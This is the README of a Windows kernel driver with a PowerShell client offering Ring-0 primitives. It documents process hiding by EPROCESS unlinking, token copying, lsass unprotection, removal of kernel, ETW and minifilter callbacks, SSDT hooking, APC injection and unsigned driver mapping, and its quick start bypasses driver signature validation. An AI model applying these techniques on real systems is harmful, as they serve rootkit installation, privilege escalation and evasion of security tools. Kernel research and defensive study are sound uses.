# KernelHelper

Windows kernel-mode WDM driver with a PowerShell client for low-level system research on x64 Windows.

> **⚠ Lab use only.** This driver exposes unrestricted Ring-0 primitives — arbitrary memory R/W, MSR, port I/O, kernel function calls — with `FILE_ANY_ACCESS`. Run in VMs or test machines with Test Signing enabled.

---

## Repository

| File | Role |
|:--|:--|
| `Shared.h` | Device names, 29 IOCTL codes (`0x801`–`0x821`), packed request structs (`#pragma pack(push, 8)`) |
| `Driver.cpp` | Kernel driver — MDL mapping, page table walker, MmCopyMemory, core-pinned MSR, pool tracker, PE mapper |
| `Helper.ps1` | PowerShell client — typed wrappers for every IOCTL + pure-PS process protection via EPROCESS patching |

---

## IOCTL Reference

All IOCTLs: `FILE_DEVICE_UNKNOWN` · `METHOD_BUFFERED` · `FILE_ANY_ACCESS`

### Memory — Virtual & Cross-Process

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x801` | `IOCTL_READ_AND_ALLOC_VA` | `Read-KernelVaToUserAlloc` | Lock kernel VA via MDL → allocate user buffer → copy. Caller frees with `Free-IntPtr -Method NtHandle` |
| `0x802` | `IOCTL_WRITE_KERNEL_VA` | `Write-KernelVaMemory` | Write to any kernel VA including read-only `.text` pages (MDL + `PAGE_READWRITE`) |
| `0x806` | `IOCTL_READ_PROCESS_MEM` | `Read-ProcessMemory` | Cross-process read via `MmCopyVirtualMemory` |
| `0x814` | `IOCTL_WRITE_PROCESS_MEM` | `Write-ProcessMemory` | Cross-process write via `MmCopyVirtualMemory` |
| `0x81E` | `IOCTL_CR0_WRITE` | `Write-KernelViaCr0` | Clear CR0.WP → write to read-only kernel VA → restore. **Blocked by Hyper-V** — use MDL method instead |
| `0x81F` | `IOCTL_MDL_WRITE` | `Write-KernelViaMdl` | Write to any kernel VA via MDL remap (`IoAllocateMdl` → `MmMapLockedPagesSpecifyCache` with RW). Works under Hyper-V |
| `0x821` | `IOCTL_MDL_PROTECT_WRITE` | `Write-KernelViaMdlProtect` | Write to any kernel VA by flipping the existing MDL mapping's protection via `MmProtectMdlSystemAddress` (no second VA alias) |
| `0x820` | `IOCTL_ATOMIC_PATCH` | `Invoke-AtomicPatch` | 8-byte atomic CAS at kernel VA via `MmMapIoSpace` physical mapping + `InterlockedCompareExchange64` |

### Memory — Physical & I/O Space

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x803` | `IOCTL_MAP_PHYSICAL_MEM` | `Map-PhysicalMemoryView` | Map `\Device\PhysicalMemory` section into caller with page-aligned offset adjustment |
| `0x804` | `IOCTL_UNMAP_PHYSICAL_MEM` | `Unmap-PhysicalMemoryView` | Unmap via `ZwUnmapViewOfSection` |
| `0x810` | `IOCTL_MAP_IO_SPACE` | `Map-IoSpaceView` | `MmMapIoSpace` + MDL user mapping with selectable cache (NonCached / Cached / WriteCombined) |
| `0x811` | `IOCTL_UNMAP_IO_SPACE` | `Unmap-IoSpaceView` | Tear down tracked I/O space mapping and free MDL |
| `0x812` | `IOCTL_READ_PHYSICAL_MEM` | `Read-PhysicalMemory` | Read physical memory — `MmCopyMemory` for RAM, auto-fallback to `MmMapIoSpace` for MMIO |
| `0x813` | `IOCTL_WRITE_PHYSICAL_MEM` | `Write-PhysicalMemory` | Write physical memory via page-aligned `MmMapIoSpace` |

### Address Translation

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x809` | `IOCTL_VA_TO_PA` | `Convert-VirtualToPhysicalAddress` | VA → PA translation for kernel or process VA (`KeStackAttachProcess`), optional page lock |
| — | — | `Resolve-KernelPhysicalAddress` | PFN database scan using `MiSystemPartition` page runs and `MiIdentifyPfn` to match target page |
| — | — | `Resolve-VaToPa` | Self-mapped PTE walk extracting `PteBase` and mask from `MiGetPteAddress`, checking 4KB / 2MB / 1GB pages |
| `0x80F` | `IOCTL_WALK_PAGE_TABLES` | `Resolve-PageTableWalk` | Manual 4-level x64 page walk: CR3 → PML4E → PDPTE → PDE → PTE. Reports 4KB / 2MB / 1GB pages |
| `0x81D` | `IOCTL_SET_PAGE_BITS` | `Set-PageBits` | Sets PTE access bits for a target VA/PID (0x228074, 16-byte input). |
| - | - | Get-PageBits | Reads/unpacks PTE flags for a target VA/PID (uses Resolve-PageTableWalk). |

### Writing to Protected / Read-Only Memory

Six methods for writing to kernel addresses that are normally read-only (`.text` sections, guard pages, etc.). Each takes a different path around page-level write protection:

| Method | PowerShell | How it works | Hyper-V safe |
|:--|:--|:--|:---:|
| **MDL Remap** | `Write-KernelViaMdl` | MDL → `MmMapLockedPagesSpecifyCache` creates a second RW alias of the same physical page | ✅ Yes |
| **MDL Protect** | `Write-KernelViaMdlProtect` | MDL → `MmProtectMdlSystemAddress` flips existing mapping to RW (no second VA) | ✅ Yes |
| **CR0.WP Clear** | `Write-KernelViaCr0` | `cli` → clear CR0.WP → write → restore. Hyper-V traps via VMCS mask → #GP | ❌ No |
| **Physical Write** | `Write-PhysicalMemory` | VA → PA → page-aligned `MmMapIoSpace` write | ✅ Yes |
| **PTE Rebind** | `Map-KernelAddress` + `Set-PageBits` | PTE CAS swap + TLB flush, or flip PTE access bits directly | ✅ Yes |
| **Atomic CAS** | `Invoke-AtomicPatch` | VA → PA → `MmMapIoSpace` + `InterlockedCompareExchange64` (8-byte swap) | ✅ Yes |

> **Note:** On any system running Hyper-V (VBS, WSL2, Docker, Credential Guard, Sandbox), the hypervisor sets CR0.WP in the VMCS `CR0_GUEST_HOST_MASK` unconditionally — not just when HVCI is enforced. Any `mov cr0` that touches bit 16 triggers a VM-exit → #GP (`STATUS_PRIVILEGED_INSTRUCTION` / `0xC0000096`). Use `Write-KernelViaMdl` as the default write method.

### Hardware I/O

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x807` | `IOCTL_PORT_READ` | `Read-IoPort` | Read 1 / 2 / 4 bytes from I/O port |
| `0x808` | `IOCTL_PORT_WRITE` | `Write-IoPort` | Write 1 / 2 / 4 bytes to I/O port |
| `0x80A` | `IOCTL_MSR_READ` | `Read-CpuMsr` | `__readmsr` — current core or pinned to a logical processor |
| `0x80B` | `IOCTL_MSR_WRITE` | `Write-CpuMsr` | `__writemsr` with optional core affinity |
| `0x817` | `IOCTL_CPUID` | `Invoke-Cpuid` | Execute `CPUID` with function + sub-function, returns EAX/EBX/ECX/EDX |

### Process & Kernel

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x80C` | `IOCTL_GET_KERNEL_MODULE` | `Get-KernelModuleInfo` | Query any loaded module's `ImageBase` + `ImageSize` via `SystemModuleInformation` |
| `0x80D` | `IOCTL_CALL_KERNEL_VA` | `Invoke-KernelFunctionAtVa` | Call any kernel function pointer with up to 12 args, returns RAX |
| `0x80E` | `IOCTL_GET_EPROCESS` | `Get-ProcessEprocess` | Resolve PID → `EPROCESS` pointer via `PsLookupProcessByProcessId` |
| `0x805` | `IOCTL_TERMINATE_PROCESS` | `Stop-TargetProcess` | Kernel-level process kill via `ObOpenObjectByPointer` → `ZwTerminateProcess` |
| `0x81C` | `IOCTL_UNLINK_EPROCESS` | `Unhook-ProcessTarget` | Kernel-level process unlink by ActiveProcessLinks manipulation |

### Kernel Pool

| Code | IOCTL | PowerShell | What it does |
|:---:|:--|:--|:--|
| `0x818` | `IOCTL_ALLOC_POOL` | `New-KernelPoolAlloc` | Allocate NonPaged pool (64 MB max) with custom tag, tracked for cleanup on unload |
| `0x819` | `IOCTL_FREE_POOL` | `Free-KernelPoolAlloc` | Free a tracked pool allocation by address + tag |

---

## PowerShell-Only

These helpers compose existing IOCTL wrappers (and, for `Map-KernelAddress -Kernel` via `Invoke-UserPteBinding`, PTE-binding IOCTLs `0x222068` / `0x22206C` = `0x81A` / `0x81B`) for:
- **Process protection:** `PS_PROTECTION` read/write in `EPROCESS`
- **Handle Enumeration:** Walk a target process's kernel `_HANDLE_TABLE` levels (`0`–`2`), decode `_OBJECT_HEADER` type indices with `ObHeaderCookie` and `ObTypeIndexTable`, and resolve object/body details (`Enum-ProcessHandles`)
- **Process Token:** Copy Process Token to Another Process Token
- **Process List:** Enum Process list based on 3 internal sources (`CidTable`, `ActiveLinks`, `CsrList`)
- **Eprocess & Thread Info:** Parse `EPROCESS` fields from PID/pointer and enumerate process threads via `ntoskrnl` export offset resolution
- **Driver mapping:** manual PE/IAT/relocation/cookie mapping into kernel space (with `MmAllocateIndependentPages` + `MmSetPageProtection` on build 22000+)
- **Callbacks:** enumeration and removal/disabling across notify & object lists
- **PTE binding:** mapping kernel VAs into user space via PTE/TLB manipulation (user-mode PTE view or kernel-side `Invoke-UserPteBinding`)
- **Object directory & Firmware:** recursive NT object namespace traversal, driver/symlink resolution, and SMBIOS/ACPI physical table decoding
- **SSDT & Shadow SSDT:** Syscall redirection via SSDT entry patching with PTE remapping, stub validation, and crash recovery (`Set-SsdtHook`), plus main/shadow table enumeration.
- **APC injection:** arbitrary kernel function execution in a target thread via KAPC
- **Kernel Timers:** enumeration and cancellation of per-processor DPC timers with DeferredRoutine → module resolution
- **Nt Call:** dynamic LdrGetDllHandle / LdrGetProcedureAddress or symbol RVA resolution with StdCall delegate invocation (Invoke-NtCall) and typed integer returns.
- **Unhooking:** scan or restore hooked `ntdll.dll` syscall stubs in any process via physical-memory patching (160+ Nt functions)
- **PDB Symbols:** PE CodeView parsing, PDB download from Microsoft Symbol Server, symbol RVA/name resolution, and struct/type field enumeration via `dbghelp.dll`
- **Processor & Interrupt State:** per-CPU `KPCR`/`KPRCB`, `GDT`, `IDT` vector/hook inspection, and `TSS64` stack pointers
- **Process Dump Reconstruction:** Rebuild PE images from MiniDump files — header/section recovery, heuristic IAT import resolution, single or batch module extraction (`Resolve-ProcessDump`)

### Process, Handles, Token & Protection

| Function | Description |
|:--|:--|
| `Get-ProcessList` | Enumerates processes across internal sources (`CidTable`, `ActiveLinks`, `CsrList` — temporarily elevates caller to `PP WinTcb` to read `csrss.exe` and restores `None` afterward) |
| `Enum-ProcessHandles` | Walks `_HANDLE_TABLE` (`TableCode` levels 0–2) for `-ProcessId` using kernel handle `-Handle`, decodes `_OBJECT_HEADER` types via `ObHeaderCookie` / `ObTypeIndexTable`, and optionally resolves object metadata (`-IncludeObjectInfo`), body details like `File`/`Process`/`Thread`/`Section`/`Key`/`SymbolicLink` (`-IncludeBodyFields`) |
| `Get-EprocessInfo` | Resolves and parses `EPROCESS` fields from `-ProcessId` or `-EprocessAddress` |
| `Get-ThreadInfo` | Enumerates threads for a `-ProcessID` by resolving `EPROCESS`/`ETHREAD`/`KTHREAD` offsets from `ntoskrnl` exports (with build fallbacks) and walking `ThreadListHead` |
| `Find-PsProtectionOffset` | Build-number lookup table for the `PS_PROTECTION` offset in `EPROCESS` (supports 10240 → 26100+) |
| `Get-ProcessProtection` | Read current protection — returns Signer name, Type (`None` / `PPL` / `PP`), raw byte |
| `Set-ProcessProtection` | Write new protection — ValidateSet tab-completion for Signer and Type, blocks PID ≤ 4 |
| `Set-ProcessToken` | Copies process token from `-SourcePid` to `-TargetPid` |
| `Set-ProcessPrivileges` | Reads/edits `_SEP_TOKEN_PRIVILEGES` bitmasks (`Present`/`Enabled`/`Default`) via PDB offsets and kernel writes |
| `Scan-PrivilegesTables` | Reads `lsasrv.dll` privilege tables (`AdtpKnownPrivilege`/`LsapKnownPrivilege`) by temporarily unprotecting `lsass` and restoring it |
| `Resolve-ProcessDump` | Reconstructs PE images from a MiniDump — rebuilds headers, resolves imports via heuristic IAT scan, writes `.nimport` sidecars; `-Module` for single, `-DumpAll` for all |

### Unhooking & Integrity

| Function | Description |
|:--|:--|
| `Invoke-UnhookProcess` | Scans or restores hooked `ntdll.dll` exports in a target process by comparing in-memory bytes against clean on-disk copies. Elevates to `PP WinTcb` for read access, resolves each function via `Resolve-ExportAddress`, diffs via `Read-ProcessMemory`, and patches via physical-memory write (`Resolve-PageTableWalk` + `Write-PhysicalMemory`). Supports `-ScanOnly` mode and covers 160+ Nt functions across process, thread, memory, section, file, registry, token, debug, ALPC, job, timer, and driver categories |

### Driver Mapping & Kernel Callbacks

| Function | Description |
|:--|:--|
| `Map-Driver` | Maps an unsigned driver into kernel space (PE sections, relocations, `/GS` cookie, IAT, chunked write, `MmSetPageProtection` on 22000+, `DRIVER_OBJECT` creation, `DriverEntry`, and `DO_DEVICE_INITIALIZING` cleanup) |
| `Enum-Callback` | Enumerates or disables/removes kernel callbacks (Process, Thread, ImageLoad, Registry, ObProcess, ObThread, Etw) via PDB RVAs, exports, -Force, OB_CALLBACK_ENTRY patching, or ETW _ETW_REG_ENTRY callback zeroing |
| `Enum-FltMgrCallbacks` | Enumerates Filter Manager filters, instances, volumes, and pre/post-operation callbacks |
| `Remove-FltCallback` | Experimental minifilter callback removal using internal Filter Manager routines |

### PTE Binding & Memory Readers

| Function | Description |
|:--|:--|
| `Invoke-UserPteBinding` | Direct wrapper for PTE bind (`0x222068`) and restore (`0x22206C`) IOCTLs |
| `Map-KernelAddress` | Remaps a target VA into user space via manual PTE/TLB manipulation (`KeFlushSingleTb`) or single-IOCTL `Invoke-UserPteBinding` (`-Kernel`) |
| `UnMap-KernelAddress` | Restores `OriginalPTE` (via `Invoke-UserPteBinding -Restore` or manual PTE view remap + `KeFlushSingleTb`) and frees the user buffer |
| `Invoke-VARead` | Safe kernel VA reader with kernel-VA check, `NtHandle` cleanup, and optional `-AsLong` (`Int64`) output |

### SSDT & Shadow SSDT

| Function | Description |
|:--|:--|
| `Set-SsdtHook` | Patches or restores (`-Remove -Context $ctx`) an SSDT entry via `Map-KernelAddress -Kernel` after validating `4C 8B D1 B8`, resolving target RVA (`-Resolve`), encoding `((RVA - ServiceTableRVA) << 4) | stackParams`, and tracking crash recovery in `ssdt_recovery.json` |
| `Get-SyscallMap` | Parses `ntdll.dll` (or `win32u.dll` with `-Shadow`) from disk, validates `4C 8B D1 B8` syscall stubs on `Nt*` exports, and maps syscall indices (`number & 0xFFF` for shadow) to function names |
| `Enum-SsdtTable` | Walks `KeServiceDescriptorTable` in kernel memory, decodes 32-bit entries (`offset >> 4` for relative offset, `offset & 0xF` for stack params), resolves VAs to modules, and flags entries outside `ntoskrnl.exe` (`-HooksOnly`) |
| `Enum-ShadowSsdtTable` | Walks descriptor 1 (`+0x20`) of `KeServiceDescriptorTableShadow` for GUI/win32k syscalls, decodes entries, resolves VAs to modules, and flags entries outside `win32k*.sys` (`-HooksOnly`) |
| `Resolve-SsdtTable` | Combines `Get-SyscallMap` with `Enum-SsdtTable` or `Enum-ShadowSsdtTable`, resolving per-module runtime bases, on-disk PE `ImageBase`s, `Sub_<VA>` fallbacks, and PDB RVAs |

### Symbols

| Function | Description |
|:--|:--|
| `Resolve-SymbolRva` | Extracts CodeView (`RSDS`) info from a PE, downloads the PDB from Microsoft's symbol server if missing, and resolves symbol RVAs via `dbghelp.dll` |
| `Resolve-SymbolName` | Reverse of `Resolve-SymbolRva` -- resolves RVA or VA back to a symbol name via `SymFromAddr` using the same PE parse + PDB download core |
| `Resolve-StructInfo` | Resolves struct fields from PDB — name, offset, size, type, bitfield position |
| `Resolve-EnumInfo` | Resolves enum members and values (unwrapping typedefs) from PDB via dbghelp.dll (SymTagEnum, TI_FINDCHILDREN, TI_GET_VALUE) |
| `Resolve-StructTree` | BFS-expands a struct tree from PDB, printing nested sub-structs with box-drawing, dedup, and configurable depth/stop-types, Flat Style |
| `Format-StructLayout` | BFS-expands a struct tree from PDB, printing nested sub-structs with box-drawing, dedup, and configurable depth/stop-types, Nested style |

### Object Namespace, Modules, Firmware

| Function | Description |
|:--|:--|
| `Parse-ObjectDirectory` | Walks the NT object directory tree starting at `ObpRootDirectoryObject` with loop detection and `-FilterPath` / `-AsObject` |
| `Parse-DriverFromDevice` | Resolves owning driver name/path from a device body or symlink with `DriverCache` |
| `Get-KernelModuleList` | Lists loaded kernel modules (`Name`, `ImageBase`, `ImageEnd`, `ImageSize`, `FullPath`) via `RtlQueryModuleInformation` |
| `Get-KernelDriverList` | Walks PsLoadedModuleList via KldrDataTableEntry (0xa0) | Source, Name, FullPath, ImageBase, ImageEnd, ImageSize, EntryPoint, EntryAddress, RawEntry |
| `Resolve-VaToModule` | Maps a kernel virtual address to its owning module name using `Get-KernelModuleList` |
| `Resolve-ExportAddress` | Parses a PE file on disk to resolve an exported function's RVA, file offset, static base, and raw bytes |
| `Dump-FirmwareTables` | Scans/reads SMBIOS and ACPI tables from physical memory and decodes structured fields using `Fw` structs |
| `Format-FirmwareTables` | Prints formatted SMBIOS and ACPI summaries and tables from `Dump-FirmwareTables` |

### Handle, IOCTL & Formatting Utilities

| Function | Description |
|:--|:--|
| `Get-DriverHandle` | Opens a handle to a driver device object (`\\??` or `\\Device`), optionally creating/starting the kernel service with `-LoadService` |
| `Assert-KernelHandle` | Throws if the provided KernelHelper handle is `IntPtr.Zero` |
| `Invoke-DriveCall` | Sends an IOCTL via `DeviceIoControl` (`-Mode 0`) or `NtDeviceIoControlFile` (`-Mode 1`) |
| `Format-HexView` | Formats a `byte[]` or unmanaged `IntPtr` buffer into `4x`, `8x`, or `16x` hex rows |

### APC Injection

| Function | Description |
|:--|:--|
| Inject-ThreadApc | Calls an arbitrary kernel function (up to 12 args) in a target thread via KAPC injection with independent code/data pages, RX flip, return-value readback, and auto-cleanup. Supports -UserMode |

### Kernel Timers

| Function | Description |
|:--|:--|
| `Enum-KernelTimer` | Enumerates or cancels per-processor DPC timers from the kernel timer table, resolving each `DeferredRoutine` to its owning module |
| `Resolve-KTimerDpcPtr` | (Internal) Decodes the XOR + rotate-encrypted DPC pointer stored in `KTIMER.Dpc` using `KiWaitAlways` / `KiWaitNever` global keys |
| `Inspect-DpcTimerBlock` | (Internal) Reads a raw 512-byte `KDPC` + paired `KTIMER` block and returns parsed fields (`DeferredRoutine`, `DeferredContext`, `DueTime`, `Period`, sibling DPC at `+0x198`) |

### Nt Call

| Function | Description |
|:--|:--|
| `Set-IntPtr` | (Internal) Marshals typed scalar fields into an unmanaged memory buffer (`IntPtr`) for `UNICODE_STRING`, `ANSI_STRING`, `OBJECT_ATTRIBUTES`, and `CLIENT_ID` structs |
| `Invoke-NtCall` | Dynamically resolves DLL exports via `LdrGetDllHandle` / `LdrGetProcedureAddress` (or symbol RVA fallback) and invokes them via `StdCall` delegates with typed integer returns |
| `Invoke-Syscall` | Resolves the SSN (system service number) for a native export and executes a direct `syscall` (or driver-backed syscall stub) with pointer-sized arguments |

### Processor & Interrupt State

| Function | Description |
|:--|:--|
| `Get-ProcessorState` | Dumps per-processor `KPCR`/`KPRCB`, `GDT`, `IDT` (with hook/ISR checks), and `TSS64` (`RSP0`/`IST*`) state for a target CPU |

**Supported Signers:** `None` · `Authenticode` · `CodeGen` · `Antimalware` · `Lsa` · `Windows` · `WinTcb` · `WinSystem` · `App`

**Offset table:**

| Build | Offset | Windows Version |
|:---:|:---:|:--|
| ≥ 26100 | `0x5FA` | Windows 11 24H2+ |
| ≥ 19041 | `0x87A` | Windows 10 20H1 → 22H2 |
| ≥ 18362 | `0x6FA` | Windows 10 19H1 / 19H2 |
| ≥ 17134 | `0x6CA` | Windows 10 1803 / 1809 |
| ≥ 14393 | `0x6C2` | Windows 10 1607 / 1703 |
| ≥ 10240 | `0x6AA` | Windows 10 1507 / 1511 |

---

## Quick Start

### Build
1. Visual Studio 2022 + **Desktop C++** + **WDK** (tested: `10.0.28000`)
2. Open solution → **Release | x64** → Build (`Ctrl+Shift+B`) → `KernelHelper.sys`

### Load
```cmd
bcdedit /set testsigning on
:: reboot if first time

sc create KernelHelper type= kernel binPath= "C:\Path\To\KernelHelper.sys"
sc start KernelHelper
```

### Use
```powershell
Clear-Host
Write-Host

$hFile    = 0L
$IsLoaded = $null -ne (Get-KernelModuleList | ? Name -Match KernelHelper.sys)

if (-not $IsLoaded) {   
    if (-not (Test-Path Function:\Invoke-SeValidateImageHeaderHook)) {
      Write-Error "Load PPLcontrol.ps1 for missing exports"
      return
    }

    # Windows 11 Case, Must Disable HVCI
    # Invoke-Driver, export from PPLcontrol.ps1
    # Invoke-Driver -DriverPath 'D:\Working Project\KernelHelper.sys' -DeviceName KernelHelper
    # $hFile = Session get from printOut

    # Windows 10 Case, HVCI is off by design
    # SeValidateImageHeaderHook, export from PPLcontrol.ps1
    Invoke-SeValidateImageHeaderHook -Install
    $hFile = Get-DriverHandle KernelHelper -LoadService
    Invoke-SeValidateImageHeaderHook -Remove
}

if ($hFile -eq 0L) {
  $hFile = Get-DriverHandle KernelHelper -LoadService
}

Assert-KernelHandle -Handle $hFile
Write-Host

try {
    
    # Job here

    $ntMod  = Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe'
    $ntBase = [Int64]$ntMod.ImageBase

    # CPUID, MSRs & KPCR/IDT/GDT/TSS
    # $cpuid = Invoke-Cpuid -Handle $hFile -FunctionId 0
    # $lstar = (Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000082).Value
    # $gs    = (Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101).Value

    <#
    # --- KPCR dump with IDT / GDT / TSS ---
    $r = Get-KpcrInfo -Handle $hFile -ProcessorIndex 0 -IncludeIDT -IncludeGDT -IncludeTSS

    # Core info
    Write-Host '=== KPCR / KPRCB ===' -ForegroundColor Cyan
    $r | Format-List -Property Processor, KpcrAddress, SelfPtr, SelfPtrValid,
        GdtBase, IdtBase, TssBase, Irql, MajorVersion, MinorVersion,
        StallScaleFactor, L2CacheSize, KdVersionBlock,
        PrcbAddress, CurrentPrcbPtr, ProcNumber,
        CurrentThread, NextThread, IdleThread,
        NestingLevel, InterruptRequest, RspBase, MxCsr,
        CpuVendor, VendorString, CpuType, CpuID, CpuStep, CpuModel, CpuStepping,
        MHz, TscFrequency, CoresPerPhysical, LogicalPerCore, InitialApicId, FeatureBits,
        Group, GroupSetMember, ParentNode,
        PrcbMajorVersion, PrcbMinorVersion, BuildType,
        KeSystemCalls, KeContextSwitches, InterruptCount, KernelTime, UserTime, DpcTime, InterruptTime

    # GDT table
    if ($r.GDT) {
        Write-Host '=== GDT ===' -ForegroundColor Cyan
        $r.GDT | Format-Table Selector, Name, Type, DPL, Present, LongMode, Base, Limit, EntrySize -AutoSize
    }

    # IDT summary (hooked only, or first 16)
    if ($r.IDT) {
        Write-Host "=== IDT === (HookedCount: $($r.HookedIDTCount))" -ForegroundColor Cyan
        $hooked = @($r.IDT | Where-Object Hooked)
        if ($hooked.Count -gt 0) {
            Write-Host '  Hooked vectors:' -ForegroundColor Yellow
            $hooked | Format-Table VectorHex, ISR, GateType, IST, Module -AutoSize
        } else {
            Write-Host '  No hooked IDT entries detected.' -ForegroundColor Green
            # Show first 32 as sample
            $r.IDT[0..31] | Format-Table VectorHex, ISR, GateType, DPL, IST -AutoSize
        }
    }

    # TSS
    if ($r.TSS) {
        Write-Host '=== TSS64 ===' -ForegroundColor Cyan
        $r.TSS | Format-List
    }
    #>

    # Read TEB->ClientId
    <#
    # mov rax, qword ptr gs:[0x30] & Ret
    $Code = 101,72,139,4,37,48,0,0,0,195
    $TEB  = Invoke-NtCall -Code ($Code) -Return IntPtr
    $RVA  = Resolve-StructInfo -TypeName 'TEB' -NoLog | ? Name -eq ClientId | select -ExpandProperty RVA
    [String]::Format(
        "  - TEB Value : {0}`n  - ProcessID : {1}`n  - ThreadID  : {2}", $TEB, 
        ([Marshal]::ReadInt64($Teb, $RVA)), 
        ([Marshal]::ReadInt64($Teb, ($RVA+8)))
    )
    Write-Host
    #>

    # Invoke, Ring 3 <> Ring 0
    <#
    # Shell Code Test: reads KUSER_SHARED_DATA usermode 0x7FFE0014
    Start-Sleep -Seconds 1
    # mov rax, qword ptr [0x7FFE0014]; ret
    $scUserTime = 0x48, 0x8B, 0x04, 0x25, 0x14, 0x00, 0xFE, 0x7F, 0xC3
    $rawTicks = Invoke-NtCall -Code $scUserTime -Return Int64
    [DateTime]::FromFileTimeUtc($rawTicks)

    Start-Sleep -Seconds 1
    # -- ntdll Test: ntdll!NtQuerySystemTime (JMP trampoline - RtlQuerySystemTime - reads KUSER_SHARED_DATA usermode 0x7FFE0014)
    $fnArgs  = ([Marshal]::AllocHGlobal(8)), 0L
    Invoke-NtCall -Dll ntdll.dll -Function NtQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- ntdll Test: ntdll!RtlQuerySystemTime (direct call, skips JMP trampoline - reads KUSER_SHARED_DATA usermode 0x7FFE0014)
    Start-Sleep -Seconds 1
    Invoke-NtCall -Dll ntdll.dll -Function RtlQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- ntdll Test: NtQuerySystemInformation class 3 (SystemTimeOfDayInformation - real syscall, returns time in struct at offset 0)
    Start-Sleep -Seconds 1
    $buf = [Marshal]::AllocHGlobal(48)
    Invoke-NtCall -Dll ntdll.dll -Function NtQuerySystemInformation -Values @(3, $buf.ToInt64(), 48, 0) | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($buf))
    [Marshal]::FreeHGlobal($buf)

    # -- syscall Test: Raw syscall instruction (mov r10,rcx / mov eax,0x5A / syscall - traps to kernel NtQuerySystemTime)
    Start-Sleep -Seconds 1
    Invoke-Syscall -Handle $hFile -Name NtQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- Ring 0 test: Kernel NtQuerySystemTime via driver IOCTL (ring 0, probes buffer, reads KUSER_SHARED_DATA kernel VA)
    Start-Sleep -Seconds 1
    $RVA = Resolve-SymbolRva -FunctionName NtQuerySystemTime
    Invoke-KernelFunctionAtVa -Handle $hFile ($ntBase + $RVA) -Args $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- Ring 0 test: Kernel KeQuerySystemTimeUnsafe via driver IOCTL (ring 0, one instruction: mov rax,[0xFFFFF78000000014])
    Start-Sleep -Seconds 1
    $RVA = Resolve-SymbolRva -FunctionName KeQuerySystemTimeUnsafe
    $RET = Invoke-KernelFunctionAtVa -Handle $hFile ($ntBase + $RVA)
    [DateTime]::FromFileTimeUtc($RET.ReturnValue)

    # -- KUSER_SHARED_DATA Ring-3: Direct usermode read of KUSER_SHARED_DATA.SystemTime (Marshal::ReadInt64 at 0x7FFE0014, no function call)
    Start-Sleep -Seconds 1
    [DateTime]::FromFileTimeUtc(
        ([Marshal]::ReadInt64([IntPtr](0x7FFE0000+0x014))))

    # -- KUSER_SHARED_DATA Ring-3 via Ring-0: Driver Read-ProcessMemory at usermode VA 0x7FFE0014 (ring 0 reads ring 3 mapping of same physical page)
    Start-Sleep -Seconds 1
    $Ret = Read-ProcessMemory -Handle $hFile -ProcessId $PID -TargetAddress (0x7FFE0000+0x014) -Size 8
    [DateTime]::FromFileTimeUtc(
       ([BitConverter]::ToInt64($Ret.Bytes, 0)))

    # -- KUSER_SHARED_DATA Ring-0: Driver Invoke-VARead at kernel VA 0xFFFFF78000000014 (ring 0 reads kernel-side mapping of same physical page)
    Start-Sleep -Seconds 1
    [DateTime]::FromFileTimeUtc(
        (Invoke-VARead -Handle $hFile -VA (0xFFFFF78000000000+0x014) -AsLong))

    # -- KUSER_SHARED_DATA Ring-0: Physical memory read (VA-PA translation then raw DIMM read via MmCopyMemory, deepest possible layer)
    Start-Sleep -Seconds 1
    $PA  = Resolve-VaToPa -Handle $hFile -Va (0xFFFFF78000000000+0x014)
    $Ret = Read-PhysicalMemory  -Handle $hFile -PhysicalAddress $PA -Size 8 -CacheType Cached -UseMmCopyMemory $true
    [DateTime]::FromFileTimeUtc(
       ([BitConverter]::ToInt64($Ret.Bytes, 0)))
    #>

    # Resolve-SymbolRva   -FunctionName MiAllocateVirtualMemory
    # Resolve-SymbolName  -Rva 6781248
    # Resolve-EnumInfo    -TypeName '_PS_PROTECTED_SIGNER' | Format-Table -AutoSize
    # Resolve-StructInfo  -TypeName "KTHREAD" | Format-Table -AutoSize
    # Resolve-StructTree  -TypeName "KTHREAD" -MaxDepth 5
    # Format-StructLayout -TypeName "KTHREAD" -MaxDepth 5

    # g_CiOptions Value
    $CiBase = Get-KernelModuleList | ? Name -EQ 'ci.dll' | select -ExpandProperty ImageBase
    $CiRVA  = Resolve-SymbolRva -BinaryPath "C:\Windows\System32\ci.dll" -FunctionName g_CiOptions
    $CiVal  = Invoke-VARead -Handle $hFile -VA ($CiBase + $CiRVA) -BlockSize 4
    $ciRaw = [System.BitConverter]::ToUInt32($CiVal, 0)
    $matchedFlags = [System.Enum]::GetValues([CodeIntegrityOptions]) | Where-Object {
        $val = [uint32]$_
        $val -ne 0 -and (($ciRaw -band $val) -eq $val)
    }
    "g_CiOptions Flags: {0}" -f ($(if ($matchedFlags) { $matchedFlags -join ', ' } else { 'None' }))

    Get-KernelModuleList | ? Name -Match KernelHelper.sys
    Get-KernelDriverList -Handle $hFile -DriverName KernelHelper.sys

    # Manual driver mapping (AdvCare)
    # Map-Driver -handle $hFile -DriverPath "D:\Software\MS Tools Pack\Post-Exploitation Tools\BYOVD\AdvCare.sys" -DriverName AdvCare -DeviceName AdvCare -DevicePrefix Device

    # Parse object directory
    # Parse-ObjectDirectory -Handle $hFile

    # Resolve-SsdtTable -Handle $hFile -Table SSDT |
    #   Format-Table -Property Index,RVA,PDB,FunctionVA,StackParams,Module,Name,Base,Sub -AutoSize

    # Read Firmware tables
    # Format-FirmwareTables -Handle $hFile
    
    # Enum kernel timers
    # Enum-KernelTimer -Handle $hFile | ? Module -NE 'No DPC' | Sort -Property Module -Descending | Format-Table -AutoSize
    
